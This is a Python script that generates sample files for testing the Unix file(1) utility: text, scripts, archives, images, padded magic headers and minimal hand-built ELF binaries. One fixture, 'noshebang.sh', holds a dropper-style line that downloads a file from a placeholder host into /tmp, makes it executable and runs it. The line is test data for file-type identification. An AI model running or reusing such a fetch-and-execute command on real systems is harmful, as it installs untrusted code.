#!/usr/bin/env python3
"""Make sample files for checking file(1): text, scripts, archives, magic
headers padded as the personas pad them, and small hand-built ELFs.

file_samples.tgz holds this script's output and file_gnu.txt what file-5.48
says of it:  python3 file_samples.py fs && tar czf file_samples.tgz fs &&
(cd fs && file *) > file_gnu.txt"""
import bz2, gzip, hashlib, io, lzma, os, sqlite3, struct, sys, tarfile, zipfile, zlib

out = sys.argv[1]
os.makedirs(out, exist_ok=True)

def put(name, data, mode=0o644):
    p = os.path.join(out, name)
    with open(p, "wb") as f:
        f.write(data)
    os.chmod(p, mode)

def pad(head, size):
    return head + b"\0" * (size - len(head))

# --- text and scripts
put("ascii.txt", b"hello world\n")
put("ascii-nonl.txt", b"hello world")
put("crlf.txt", b"one\r\ntwo\r\n")
put("cr.txt", b"one\rtwo\r")
put("long.txt", b"x" * 400 + b"\n")
put("utf8.txt", "héllo wörld\n".encode())
put("utf8-bom.txt", b"\xef\xbb\xbfhello\n")
put("latin1.txt", b"h\xe9llo w\xf6rld\n")
put("empty", b"")
put("one-nl", b"\n")
put("json.json", b'{"name": "x", "n": 1}\n')
put("html.html", b"<!DOCTYPE html>\n<html><head><title>x</title></head><body></body></html>\n")
put("xml.xml", b'<?xml version="1.0" encoding="UTF-8"?>\n<a><b/></a>\n')
put("c.c", b"#include <stdio.h>\n\nint main(void)\n{\n\treturn 0;\n}\n")
put("sh.sh", b"#!/bin/sh\necho hi\n", 0o755)
put("sh-644.sh", b"#!/bin/sh\necho hi\n")
put("bash.sh", b"#!/bin/bash\necho hi\n", 0o755)
put("envbash.sh", b"#!/usr/bin/env bash\necho hi\n", 0o755)
put("py.py", b"#!/usr/bin/env python3\nprint(1)\n", 0o755)
put("py3.py", b"#!/usr/bin/python3\nprint(1)\n", 0o755)
put("perl.pl", b"#!/usr/bin/perl\nprint 1;\n", 0o755)
put("ash.sh", b"#!/bin/ash\necho hi\n", 0o755)
put("node.js", b"#!/usr/bin/env node\nconsole.log(1)\n", 0o755)
put("php.php", b"<?php echo 1; ?>\n")
put("noshebang.sh", b"cd /tmp; wget http://x/y; chmod +x y; ./y\n", 0o755)
put("passwd", b"root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n")
put("pem-rsa.key", b"-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA\n-----END RSA PRIVATE KEY-----\n", 0o600)
put("pem-priv.key", b"-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkq\n-----END PRIVATE KEY-----\n", 0o600)
put("openssh.key", b"-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n-----END OPENSSH PRIVATE KEY-----\n", 0o600)
put("cert.pem", b"-----BEGIN CERTIFICATE-----\nMIIDdzCCAl+gAwIBAgIE\n-----END CERTIFICATE-----\n")
put("id_rsa.pub", b"ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7 user@host\n")
put("id_ed25519.pub", b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA user@host\n")
put("random.bin", hashlib.sha512(b"x").digest() * 4)
put("zeros.bin", b"\0" * 100)

# --- archives and compressed data, made as the tools make them
raw = b"hello world\n" * 10
buf = io.BytesIO()
with gzip.GzipFile(filename="hello.txt", mode="wb", fileobj=buf, mtime=1765454400) as g:
    g.write(raw)
put("hello.txt.gz", buf.getvalue())
buf = io.BytesIO()
with gzip.GzipFile(filename="", mode="wb", fileobj=buf, mtime=0) as g:
    g.write(raw)
put("noname.gz", buf.getvalue())
put("hello.bz2", bz2.compress(raw))
put("hello.xz", lzma.compress(raw))
buf = io.BytesIO()
with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("a.txt", raw)
put("a.zip", buf.getvalue())
buf = io.BytesIO()
with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("META-INF/MANIFEST.MF", b"Manifest-Version: 1.0\r\n\r\n")
put("a.jar", buf.getvalue())
buf = io.BytesIO()
with tarfile.open(fileobj=buf, mode="w", format=tarfile.GNU_FORMAT) as t:
    ti = tarfile.TarInfo("a.txt"); ti.size = len(raw); ti.mtime = 1765454400
    t.addfile(ti, io.BytesIO(raw))
put("gnu.tar", buf.getvalue())
buf = io.BytesIO()
with tarfile.open(fileobj=buf, mode="w", format=tarfile.USTAR_FORMAT) as t:
    ti = tarfile.TarInfo("a.txt"); ti.size = len(raw); ti.mtime = 1765454400
    t.addfile(ti, io.BytesIO(raw))
put("ustar.tar", buf.getvalue())
put("ustar.tar.gz", gzip.compress(buf.getvalue(), mtime=0))
db = os.path.join(out, "db.sqlite")
if os.path.exists(db):
    os.remove(db)
c = sqlite3.connect(db); c.execute("create table t(a)"); c.commit(); c.close()
def png(w, h):
    def chunk(t, d):
        return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d))
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 6, 0, 0, 0)) +
            chunk(b"IDAT", zlib.compress(b"\0" + b"\0\0\xff\xff" * w)) + chunk(b"IEND", b""))
put("img.png", png(1, 1))
put("img.gif", b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;")
put("img.jpg", b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00\xff\xd9")
put("doc.pdf", b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n1 0 obj\n<<>>\nendobj\ntrailer\n<<>>\n%%EOF\n")

# --- the personas' padded magic headers
heads = {
    "pad-elf": b"\x7fELF\x02\x01\x01\x00",
    "pad-pe": b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff",
    "pad-jar": b"PK\x03\x04\x14\x00\x08\x08\x08\x00",
    "pad-zip": b"PK\x03\x04\x14\x00\x00\x00\x08\x00",
    "pad-gzip": b"\x1f\x8b\x08\x00\x00\x00\x00\x00\x00\x03",
    "pad-png": b"\x89PNG\r\n\x1a\n\x00\x00\x00\x0dIHDR",
    "pad-pdf": b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n",
    "pad-h2": b"H:2,block:2,blockSize:1000,chunk:1b4,created:18e2f1c7a40,format:2,version:1b4,fletcher:6c1d0b12\n",
    "pad-jks": b"\xfe\xed\xfe\xed\x00\x00\x00\x02\x00\x00\x00\x01",
    "pad-bmp": b"BM\x36\x00\x04\x00\x00\x00\x00\x00\x36\x00\x00\x00",
    "pad-msi": b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1\x00\x00\x00\x00",
    "pad-sqlite": b"SQLite format 3\x00",
}
for name, head in heads.items():
    put(name, pad(head, 4096), 0o755 if name in ("pad-elf", "pad-pe") else 0o644)

# --- ELF: the personas' 64-byte stubs, and hand-built binaries
def stub(cls, data, typ, mach, flags=0):
    bo = "<" if data == 1 else ">"
    h = bytearray(64)
    h[0:4] = b"\x7fELF"; h[4] = cls; h[5] = data; h[6] = 1
    struct.pack_into(bo + "HHI", h, 16, typ, mach, 1)
    if cls == 2:
        struct.pack_into(bo + "IHHHHHH", h, 48, flags, 64, 56, 0, 64, 0, 0)
    else:
        struct.pack_into(bo + "IHHHHHH", h, 36, flags, 52, 32, 0, 40, 0, 0)
    return bytes(h)
put("stub-x86_64", stub(2, 1, 3, 62), 0o755)
put("stub-x86_64-big", pad(stub(2, 1, 3, 62), 141_000), 0o755)
put("stub-aarch64", stub(2, 1, 3, 183), 0o755)
put("stub-riscv", stub(2, 1, 3, 243, 5), 0o755)
put("stub-loongarch", stub(2, 1, 3, 258, 0x43), 0o755)
put("stub-i386-exec", stub(1, 1, 2, 3), 0o755)
put("stub-arm-exec", stub(1, 1, 2, 40, 0x05000000), 0o755)
put("stub-mips-exec", stub(1, 2, 2, 8, 0x70001001), 0o755)

def note(name, typ, desc):
    n = name + b"\0"
    def a4(b):
        return b + b"\0" * (-len(b) % 4)
    return struct.pack("<III", len(n), len(desc), typ) + a4(n) + a4(desc)

def elf(cls=2, data=1, typ=3, mach=62, flags=0, osabi=0, interp=None, pie=False, dynamic=None,
        buildid=True, abi=(3, 2, 0), gobuild=None, symtab=False, debug=False, sections=True, shoff_past_eof=False):
    """Build a minimal ELF. dynamic defaults to whether there is an interpreter or pie."""
    if dynamic is None:
        dynamic = interp is not None or pie
    bo = "<" if data == 1 else ">"
    w = 8 if cls == 2 else 4
    ehsize, phent, shent = (64, 56, 64) if cls == 2 else (52, 32, 40)
    blobs = []  # (section name, type, bytes, segment type or None)
    if interp:
        blobs.append((".interp", 1, interp.encode() + b"\0", 3))
    notes = b""
    if buildid:
        notes_bid = note(b"GNU", 3, hashlib.sha1(repr((mach, interp, pie, symtab)).encode()).digest())
        blobs.append((".note.gnu.build-id", 7, notes_bid, 4))
    if abi:
        blobs.append((".note.ABI-tag", 7, note(b"GNU", 1, struct.pack(bo + "IIII", 0, *abi)), 4))
    if gobuild:
        blobs.append((".note.go.buildid", 7, note(b"Go\0", 4, gobuild.encode()), 4))
    if dynamic:
        ent = struct.Struct(bo + ("qQ" if cls == 2 else "iI"))
        dyn = b""
        if pie:
            dyn += ent.pack(0x6ffffffb, 0x08000000)
        dyn += ent.pack(0, 0)
        blobs.append((".dynamic", 6, dyn, 2))
    blobs.append((".text", 1, b"\x90" * 16, None))
    if symtab:
        sym = b"\0" * (24 if cls == 2 else 16)
        blobs.append((".symtab", 2, sym, None))
        blobs.append((".strtab", 3, b"\0", None))
    if debug:
        blobs.append((".debug_info", 1, b"\0" * 16, None))
    segs = [b for b in blobs if b[3] is not None]
    phnum = len(segs) + 1  # plus one PT_LOAD
    off = ehsize + phnum * phent
    placed = []
    body = b""
    for name, styp, b, seg in blobs:
        while (off + len(body)) % w:
            body += b"\0"
        placed.append((name, styp, off + len(body), len(b), seg))
        body += b
    shstr = b"\0" + b"".join(p[0].encode() + b"\0" for p in placed) + b".shstrtab\0"
    while (off + len(body)) % w:
        body += b"\0"
    shstr_off = off + len(body)
    body += shstr
    while (off + len(body)) % w:
        body += b"\0"
    shoff = off + len(body)
    total = shoff
    # program headers
    ph = b""
    def phdr(ptype, poff, size, pflags=4):
        if cls == 2:
            return struct.pack(bo + "IIQQQQQQ", ptype, pflags, poff, poff, poff, size, size, 8)
        return struct.pack(bo + "IIIIIIII", ptype, poff, poff, poff, size, size, pflags, 4)
    ph += phdr(1, 0, total, 5)
    for name, styp, poff, size, seg in placed:
        if seg is not None:
            ph += phdr(seg, poff, size)
    # section headers
    sh = b"\0" * shent
    names = {}
    pos = 1
    for p in placed:
        names[p[0]] = pos; pos += len(p[0]) + 1
    shstr_name = pos
    for name, styp, poff, size, seg in placed:
        link = len(placed) + 0 if name == ".symtab" else 0  # .strtab follows .symtab
        if name == ".symtab":
            link = [q[0] for q in placed].index(".strtab") + 1
        entsize = (24 if cls == 2 else 16) if name == ".symtab" else 0
        if cls == 2:
            sh += struct.pack(bo + "IIQQQQIIQQ", names[name], styp, 2, poff, poff, size, link, 0, w, entsize)
        else:
            sh += struct.pack(bo + "IIIIIIIIII", names[name], styp, 2, poff, poff, size, link, 0, w, entsize)
    if cls == 2:
        sh += struct.pack(bo + "IIQQQQIIQQ", shstr_name, 3, 0, 0, shstr_off, len(shstr), 0, 0, 1, 0)
    else:
        sh += struct.pack(bo + "IIIIIIIIII", shstr_name, 3, 0, 0, shstr_off, len(shstr), 0, 0, 1, 0)
    shnum = len(placed) + 2
    h = bytearray(ehsize)
    h[0:4] = b"\x7fELF"; h[4] = cls; h[5] = data; h[6] = 1; h[7] = osabi
    if cls == 2:
        struct.pack_into(bo + "HHIQQQIHHHHHH", h, 16, typ, mach, 1, 0x1000, ehsize,
                         (shoff + 4096 if shoff_past_eof else shoff) if sections else 0,
                         flags, ehsize, phent, phnum, shent, shnum if sections else 0, shnum - 1 if sections else 0)
    else:
        struct.pack_into(bo + "HHIIIIIHHHHHH", h, 16, typ, mach, 1, 0x1000, ehsize,
                         (shoff + 4096 if shoff_past_eof else shoff) if sections else 0,
                         flags, ehsize, phent, phnum, shent, shnum if sections else 0, shnum - 1 if sections else 0)
    return bytes(h) + ph + body + (sh if sections else b"")

LD64 = "/lib64/ld-linux-x86-64.so.2"
put("elf-pie", elf(interp=LD64, pie=True), 0o755)
put("elf-pie-symtab", elf(interp=LD64, pie=True, symtab=True), 0o755)
put("elf-pie-debug", elf(interp=LD64, pie=True, symtab=True, debug=True), 0o755)
put("elf-exec-dyn", elf(typ=2, interp=LD64), 0o755)
put("elf-static", elf(typ=2, osabi=3), 0o755)
put("elf-static-sysv", elf(typ=2, abi=None, buildid=False), 0o755)
put("elf-static-pie", elf(pie=True, osabi=3), 0o755)
put("elf-so", elf(dynamic=True, abi=None), 0o755)
put("elf-so-glibc", elf(osabi=3, interp=LD64), 0o755)
put("elf-rel", elf(typ=1, buildid=False, abi=None, symtab=True), 0o644)
put("elf-go", elf(typ=2, buildid=False, abi=None, gobuild="abc/def/ghi/jkl", symtab=True, debug=True), 0o755)
put("elf-go-stripped", elf(typ=2, buildid=False, abi=None, gobuild="abc/def/ghi/jkl"), 0o755)
put("elf-arm-static", elf(cls=1, typ=2, mach=40, flags=0x05000000, buildid=False, abi=None), 0o755)
put("elf-arm-static-symtab", elf(cls=1, typ=2, mach=40, flags=0x05000000, buildid=False, abi=None, symtab=True), 0o755)
put("elf-arm-oabi", elf(cls=1, typ=2, mach=40, flags=0, buildid=False, abi=None), 0o755)
put("elf-armhf-pie", elf(cls=1, typ=3, mach=40, flags=0x05000400, interp="/lib/ld-linux-armhf.so.3", pie=True), 0o755)
put("elf-mips-static", elf(cls=1, data=2, typ=2, mach=8, flags=0x00001007, buildid=False, abi=None), 0o755)
put("elf-mipsel-static", elf(cls=1, data=1, typ=2, mach=8, flags=0x00001007, buildid=False, abi=None), 0o755)
put("elf-mips32r2", elf(cls=1, data=2, typ=2, mach=8, flags=0x70001001, buildid=False, abi=None), 0o755)
put("elf-ppc-static", elf(cls=1, data=2, typ=2, mach=20, buildid=False, abi=None), 0o755)
put("elf-sh4-static", elf(cls=1, data=1, typ=2, mach=42, buildid=False, abi=None), 0o755)
put("elf-m68k-static", elf(cls=1, data=2, typ=2, mach=4, buildid=False, abi=None), 0o755)
put("elf-sparc-static", elf(cls=1, data=2, typ=2, mach=2, buildid=False, abi=None), 0o755)
put("elf-i386-static", elf(cls=1, typ=2, mach=3, buildid=False, abi=None), 0o755)
put("elf-i386-dyn", elf(cls=1, typ=2, mach=3, interp="/lib/ld-linux.so.2", abi=(2, 6, 18)), 0o755)
put("elf-aarch64-pie", elf(mach=183, interp="/lib/ld-linux-aarch64.so.1", pie=True, abi=(3, 7, 0)), 0o755)
put("elf-aarch64-static", elf(typ=2, mach=183, buildid=False, abi=None), 0o755)
put("elf-riscv-pie", elf(mach=243, flags=5, interp="/lib/ld-linux-riscv64-lp64d.so.1", pie=True, abi=(4, 15, 0)), 0o755)
put("elf-loongarch-pie", elf(mach=258, flags=0x43, interp="/lib64/ld-linux-loongarch-lp64d.so.1", pie=True, abi=(5, 19, 0)), 0o755)
put("elf-ppc64le", elf(mach=21, flags=2, interp="/lib64/ld64.so.2", pie=True, abi=(3, 10, 0)), 0o755)
put("elf-s390x", elf(data=2, mach=22, interp="/lib/ld64.so.1", pie=True), 0o755)
put("elf-nosections", elf(typ=2, buildid=False, abi=None, sections=False), 0o755)
put("elf-arm-nosections", elf(cls=1, typ=2, mach=40, flags=0x05000000, buildid=False, abi=None, sections=False), 0o755)
put("elf-shoff-past-eof", elf(typ=2, buildid=False, abi=None, shoff_past_eof=True), 0o755)
put("elf-musl", elf(mach=62, interp="/lib/ld-musl-x86_64.so.1", pie=True, abi=None), 0o755)
put("elf-upx", elf(typ=2, buildid=False, abi=None, sections=False) + b"\0" * 64 + b"UPX!" + b"\0" * 60, 0o755)
